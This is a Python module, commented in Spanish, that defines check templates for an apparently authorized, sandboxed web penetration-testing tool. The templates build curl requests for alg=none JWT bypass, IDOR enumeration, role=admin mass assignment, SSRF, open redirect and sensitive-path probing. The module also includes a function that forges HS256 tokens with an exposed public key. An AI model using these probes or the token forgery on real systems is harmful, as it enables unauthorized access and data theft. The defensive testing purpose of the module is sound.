"""Plantillas propias de comprobación (Fase 6.1).

Cada plantilla genera argv ``curl`` de la lista blanca del ejecutor
sandbox contra el objetivo del contrato. No hay shell libre ni código
de terceros: son comprobaciones originales, acotadas y reproducibles,
con el indicador que confirma el hallazgo y la corrección asociada.
La puerta del contrato decide antes de ejecutar, como siempre.
"""

from __future__ import annotations

import base64
import json
import re
from dataclasses import dataclass

from .especialistas import _JWT_ALG_NONE, _base_url, _curl

_RE_RUTA = re.compile(r"^/[A-Za-z0-9._~%/-]{0,128}$")


@dataclass(frozen=True)
class Plantilla:
    clave: str
    nombre: str
    clase: str
    severidad: str
    cwe: str
    descripcion: str
    indicador: str
    correccion: str

    def acciones(self, host: str, puerto: int | None,
                 **parametros) -> list[list[str]]:
        funcion = _GENERADORES[self.clave]
        return funcion(host, puerto, **parametros)


def _id_valido(valor: object, defecto: int = 1) -> int:
    try:
        numero = int(valor)  # type: ignore[arg-type]
    except (TypeError, ValueError):
        return defecto
    return numero if 1 <= numero <= 100000 else defecto


def _ruta_valida(valor: object, defecto: str) -> str:
    ruta = str(valor or defecto)
    if not _RE_RUTA.match(ruta) or ".." in ruta:
        raise ValueError(f"ruta de plantilla no válida: {ruta!r}")
    return ruta


def _cabeceras(host, puerto, **_):
    base = _base_url(host, puerto)
    return [_curl(f"{base}/", "-I")]


def _cors(host, puerto, **_):
    base = _base_url(host, puerto)
    # El Origin es un valor de cabecera, no un destino de red: la
    # petición va solo al objetivo del contrato.
    return [_curl(f"{base}/api/Users", "-H",
                  "Origin: https://optimus.invalid")]


def _jwt_alg_none(host, puerto, **_):
    base = _base_url(host, puerto)
    return [
        _curl(f"{base}/rest/user/whoami", "-H",
              f"Authorization: Bearer {_JWT_ALG_NONE}"),
        _curl(f"{base}/api/Users", "-H",
              f"Authorization: Bearer {_JWT_ALG_NONE}"),
    ]


def _jwt_confusion(host, puerto, **_):
    # Confusión RS256→HS256: primero se comprueba si la clave pública
    # está expuesta; forjar el token con ella es el paso de seguimiento
    # encadenado dentro del laboratorio (ver distribuidor).
    base = _base_url(host, puerto)
    return [
        _curl(f"{base}/encryptionkeys/jwt.pub"),
        _curl(f"{base}/.well-known/jwks.json"),
        _curl(f"{base}/rest/user/whoami", "-H",
              f"Authorization: Bearer {_JWT_ALG_NONE}"),
    ]


def _idor(host, puerto, **parametros):
    base = _base_url(host, puerto)
    recurso = _ruta_valida(parametros.get("recurso"), "/api/Users")
    primero = _id_valido(parametros.get("id"), 1)
    return [_curl(f"{base}{recurso}/{primero + i}") for i in range(3)]


def _mass_assignment(host, puerto, **_):
    base = _base_url(host, puerto)
    cuerpo = json.dumps({
        "email": "optimus-lab@example.invalid",
        "password": "OptimusLab123!",
        "role": "admin",
    })
    return [_curl(f"{base}/api/Users", "-X", "POST", "-H",
                  "Content-Type: application/json", "-d", cuerpo)]


def _open_redirect(host, puerto, **_):
    base = _base_url(host, puerto)
    # Fase 10: destino marcador .invalid con la URL de la lista
    # blanca como subcadena (bypass); curl sin -L nunca lo visita.
    return [_curl(f"{base}/redirect?to=https://optimus.invalid/"
                  "optimus-lab?pwned=https://github.com/juice-shop/"
                  "juice-shop")]


def _ssrf(host, puerto, **_):
    base = _base_url(host, puerto)
    # Fase 10.4: multipart, no JSON/urlencoded (corridas 13 y 14).
    return [_curl(f"{base}/profile/image/url", "-X", "POST",
                  "-F",
                  f"imageUrl=http://localhost:{puerto or 80}"
                  "/robots.txt")]


def _subida(host, puerto, **_):
    base = _base_url(host, puerto)
    # Solo superficie: GET a la ruta de subida y a la de memorias.
    # Nunca se sube código ejecutable.
    return [_curl(f"{base}/file-upload"), _curl(f"{base}/rest/memories")]


_RUTAS_SENSIBLES = (
    "/.git/HEAD", "/.git/config", "/.env", "/ftp", "/metrics",
    "/api-docs", "/swagger.json", "/openapi.json", "/robots.txt",
    "/backup.zip", "/config.json",
    "/rest/admin/application-configuration",
)


def _rutas_sensibles(host, puerto, **_):
    base = _base_url(host, puerto)
    return [_curl(f"{base}{ruta}") for ruta in _RUTAS_SENSIBLES]


def _graphql(host, puerto, **_):
    base = _base_url(host, puerto)
    cuerpo = json.dumps({
        "query": "{__schema{queryType{name} types{name}}}"})
    return [
        _curl(f"{base}/graphql", "-X", "POST", "-H",
              "Content-Type: application/json", "-d", cuerpo),
        _curl(f"{base}/graphql?query=%7B__typename%7D"),
    ]


def _api_metodos(host, puerto, **parametros):
    base = _base_url(host, puerto)
    recurso = _ruta_valida(parametros.get("recurso"), "/api/Users")
    return [
        _curl(f"{base}{recurso}", "-X", "OPTIONS"),
        _curl(f"{base}{recurso}", "-X", "HEAD"),
    ]


_GENERADORES = {
    "cabeceras-seguridad": _cabeceras,
    "cors-origen-reflejado": _cors,
    "jwt-alg-none": _jwt_alg_none,
    "jwt-confusion-clave-publica": _jwt_confusion,
    "idor-lectura": _idor,
    "mass-assignment-registro": _mass_assignment,
    "open-redirect": _open_redirect,
    "ssrf-destino-contrato": _ssrf,
    "subida-archivos-superficie": _subida,
    "rutas-sensibles": _rutas_sensibles,
    "graphql-introspeccion": _graphql,
    "api-metodos": _api_metodos,
}

PLANTILLAS: dict[str, Plantilla] = {p.clave: p for p in (
    Plantilla(
        "cabeceras-seguridad", "Cabeceras de seguridad ausentes",
        "cabeceras-configuracion", "media", "CWE-693",
        "Comprueba CSP, X-Content-Type-Options, X-Frame-Options y "
        "Strict-Transport-Security en la portada.",
        "Respuesta 200 sin alguna de las cabeceras listadas.",
        "Añadir las cabeceras en el servidor o proxy inverso y "
        "verificar con la misma petición."),
    Plantilla(
        "cors-origen-reflejado", "CORS con origen reflejado",
        "control-acceso-idor", "alta", "CWE-942",
        "Envía un Origin ajeno y comprueba si se refleja en "
        "Access-Control-Allow-Origin, sobre todo con credenciales.",
        "Access-Control-Allow-Origin refleja el Origin enviado.",
        "Lista blanca explícita de orígenes; nunca reflejar el Origin "
        "ni combinar * con credenciales."),
    Plantilla(
        "jwt-alg-none", "JWT alg=none aceptado",
        "autenticacion-jwt", "critica", "CWE-347",
        "Presenta un JWT sin firma (alg=none) a endpoints de identidad "
        "y de administración.",
        "Respuesta 200 con datos de sesión/admin usando el token sin "
        "firma.",
        "Rechazar alg=none, fijar el algoritmo esperado en el "
        "servidor y verificar siempre la firma."),
    Plantilla(
        "jwt-confusion-clave-publica",
        "Confusión de algoritmo JWT con clave pública expuesta",
        "autenticacion-jwt", "critica", "CWE-347",
        "Comprueba si la clave pública RS256 está expuesta; con ella "
        "un servidor que acepte HS256 permite forjar tokens.",
        "Clave pública descargable y/o token forjado aceptado en el "
        "seguimiento encadenado.",
        "Fijar RS256 en el verificador, no aceptar HS256 con la clave "
        "pública y rotar claves."),
    Plantilla(
        "idor-lectura", "IDOR/BOLA de lectura por id secuencial",
        "control-acceso-idor", "alta", "CWE-862",
        "Lee ids consecutivos de un recurso sin sesión o con sesión "
        "ajena y compara respuestas.",
        "200 con datos de otro usuario/objeto al cambiar el id.",
        "Autorización por objeto en cada petición e ids no "
        "enumerables o comprobación de propiedad."),
    Plantilla(
        "mass-assignment-registro",
        "Mass assignment en registro (role=admin)",
        "control-acceso-idor", "alta", "CWE-915",
        "Registra una cuenta de laboratorio inyectando role=admin en "
        "el cuerpo y comprueba el rol devuelto.",
        "La cuenta creada devuelve role admin o accede a rutas admin.",
        "Lista blanca de campos asignables; el rol lo fija el "
        "servidor, nunca el cliente."),
    Plantilla(
        "open-redirect", "Open redirect",
        "open-redirect", "media", "CWE-601",
        "Pide la ruta de redirección hacia un destino del propio "
        "blanco y revisa la cabecera Location sin seguirla.",
        "3xx con Location igual al destino indicado sin validar.",
        "Lista blanca de destinos relativos o de dominios propios."),
    Plantilla(
        "ssrf-destino-contrato", "SSRF hacia destino del contrato",
        "ssrf", "alta", "CWE-918",
        "Pide al servidor que descargue una URL del propio objetivo "
        "del contrato (nunca terceros ni metadatos de nube).",
        "El servidor descarga y guarda/devuelve el contenido pedido.",
        "Lista blanca de destinos, bloquear rangos internos y "
        "validar la URL tras resolver DNS."),
    Plantilla(
        "subida-archivos-superficie",
        "Superficie de subida de archivos",
        "subida-archivos", "media", "CWE-434",
        "Localiza rutas de subida y listados de archivos sin subir "
        "código ejecutable.",
        "Ruta de subida accesible o listado de subidas sin sesión.",
        "Validar tipo/tamaño en servidor, renombrar, servir desde "
        "otro origen sin ejecución."),
    Plantilla(
        "rutas-sensibles", "Rutas sensibles expuestas",
        "exposicion-datos", "alta", "CWE-200",
        "Pide .git, .env, /ftp, métricas y documentación de API sin "
        "autenticación.",
        "200 con contenido sensible en alguna ruta.",
        "Retirar del despliegue, denegar en el servidor y rotar "
        "secretos expuestos."),
    Plantilla(
        "graphql-introspeccion", "Introspección GraphQL activa",
        "exposicion-datos", "media", "CWE-200",
        "Consulta __schema y __typename en /graphql.",
        "Respuesta con el esquema completo de la API.",
        "Desactivar introspección en producción y exigir "
        "autenticación/autorización por campo."),
    Plantilla(
        "api-metodos", "Métodos HTTP de API expuestos",
        "api", "baja", "CWE-749",
        "OPTIONS y HEAD sobre el recurso para ver métodos declarados.",
        "Allow con métodos de escritura sin autenticación.",
        "Desactivar métodos no usados y exigir autenticación en "
        "escritura."),
)}


def listar_plantillas() -> list[Plantilla]:
    return [PLANTILLAS[clave] for clave in sorted(PLANTILLAS)]


def acciones_plantillas(host: str, puerto: int | None,
                        claves: list[str] | None = None,
                        ) -> list[tuple[Plantilla, list[str]]]:
    """(plantilla, argv) de todas o de las claves pedidas."""
    seleccion = claves or sorted(PLANTILLAS)
    salida: list[tuple[Plantilla, list[str]]] = []
    for clave in seleccion:
        plantilla = PLANTILLAS[clave]
        for argv in plantilla.acciones(host, puerto):
            salida.append((plantilla, argv))
    return salida


def jwt_hs256_con_clave_publica(clave_publica: bytes,
                                payload: dict) -> str:
    """Forja un JWT HS256 firmado con la clave pública (laboratorio).

    Solo para el encadenado dentro del contrato: si el blanco acepta
    este token, hay confusión de algoritmo. No es una credencial real
    fuera del laboratorio autorizado.
    """
    import hashlib
    import hmac

    def b64(datos: bytes) -> str:
        return base64.urlsafe_b64encode(datos).rstrip(b"=").decode()

    cabecera = b64(json.dumps(
        {"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
    cuerpo = b64(json.dumps(payload, separators=(",", ":")).encode())
    firma = hmac.new(clave_publica, f"{cabecera}.{cuerpo}".encode(),
                     hashlib.sha256).digest()
    return f"{cabecera}.{cuerpo}.{b64(firma)}"
